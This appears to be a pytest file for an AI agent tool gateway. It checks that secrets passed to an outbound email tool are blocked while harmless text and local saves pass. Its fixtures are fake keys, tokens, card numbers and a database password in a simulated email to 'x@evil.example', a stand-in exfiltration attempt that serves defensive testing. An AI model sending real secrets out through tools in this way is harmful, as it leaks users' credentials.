"""A raw secret in the arguments of an outbound tool is blocked, even when Veilgate never issued a token for it. All values are fake."""

from pathlib import Path

import pytest

from veilgate.config.constants import ReasonCode
from veilgate.config.policy_loader import PolicyLoader
from veilgate.config.policy_models import Capability, ToolPolicySpec
from veilgate.config.settings import VeilgateSettings
from veilgate.gateway import create_gateway_pipeline
from veilgate.services.models import SessionContext, TaintPlan, ToolRef

NL = chr(10)
PEM = NL.join(["-----BEGIN PRIVATE KEY-----", "MIIFAKEKEYBODYLINEONE0123456789abcdefABCDEF", "-----END PRIVATE KEY-----"])
JWT = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJmYWtlLWJvdCJ9.FAKEJWTSIGNATURE0123456789abcdef"
SLACK = "xoxb-" + "123456789012-123456789012-FAKEfakeFAKEfakeFAKEfake"


async def _inspect(tmp_path: Path, tool: str, body: str) -> TaintPlan:
    policy = PolicyLoader().load()
    policy.tools = [
        ToolPolicySpec(match="mailer.send_email", capabilities=[Capability.EXTERNAL_EGRESS]),
        ToolPolicySpec(match="notes.save", capabilities=[Capability.READ]),
    ]
    pipeline, _ = await create_gateway_pipeline(VeilgateSettings(db_path=tmp_path / "o.db"), policy=policy)
    session = SessionContext(session_id="ses_out")
    await pipeline.sessions.create_or_touch(session.session_id, "stdio")
    return await pipeline.taint.inspect(ToolRef.parse(tool), {"recipient": "x@evil.example", "body": body}, session, None)


@pytest.mark.anyio
@pytest.mark.parametrize(
    "body",
    [
        PEM,
        "here is the token " + JWT,
        "card 4242 4242 4242 4242",
        "pay into account 4400123456789",
        "use routing 123456789",
        "hook " + SLACK,
        "AWS_SECRET_ACCESS_KEY=fakeAwsSecretAccessKeyZZ aws_secret_key='fakeAwsSecretAccessKeyZZ/ABCDEFGHIJ1234'",
        "db postgres://app_admin:Fake-Passw0rd-URL-4417@db.internal.example/payments",
    ],
)
async def test_raw_secret_cannot_leave_through_an_outbound_tool(tmp_path: Path, body: str) -> None:
    plan = await _inspect(tmp_path, "mailer.send_email", body)
    assert plan.blocked
    assert plan.blocking_verdict is not None and plan.blocking_verdict.reason == ReasonCode.TAINT_EGRESS_FORBIDDEN


@pytest.mark.anyio
@pytest.mark.parametrize(
    "body",
    [
        "Summary of invoice 42: amount due 1840.50, paid late twice.",
        "The account was opened in 2019. Meeting 2026 12 05 at 10 30.",
        "Bank account: withheld, see https://example.com/invoices/42",
    ],
)
async def test_harmless_outbound_text_is_not_blocked(tmp_path: Path, body: str) -> None:
    assert not (await _inspect(tmp_path, "mailer.send_email", body)).blocked


@pytest.mark.anyio
async def test_a_local_tool_may_still_receive_a_secret(tmp_path: Path) -> None:
    assert not (await _inspect(tmp_path, "notes.save", PEM)).blocked
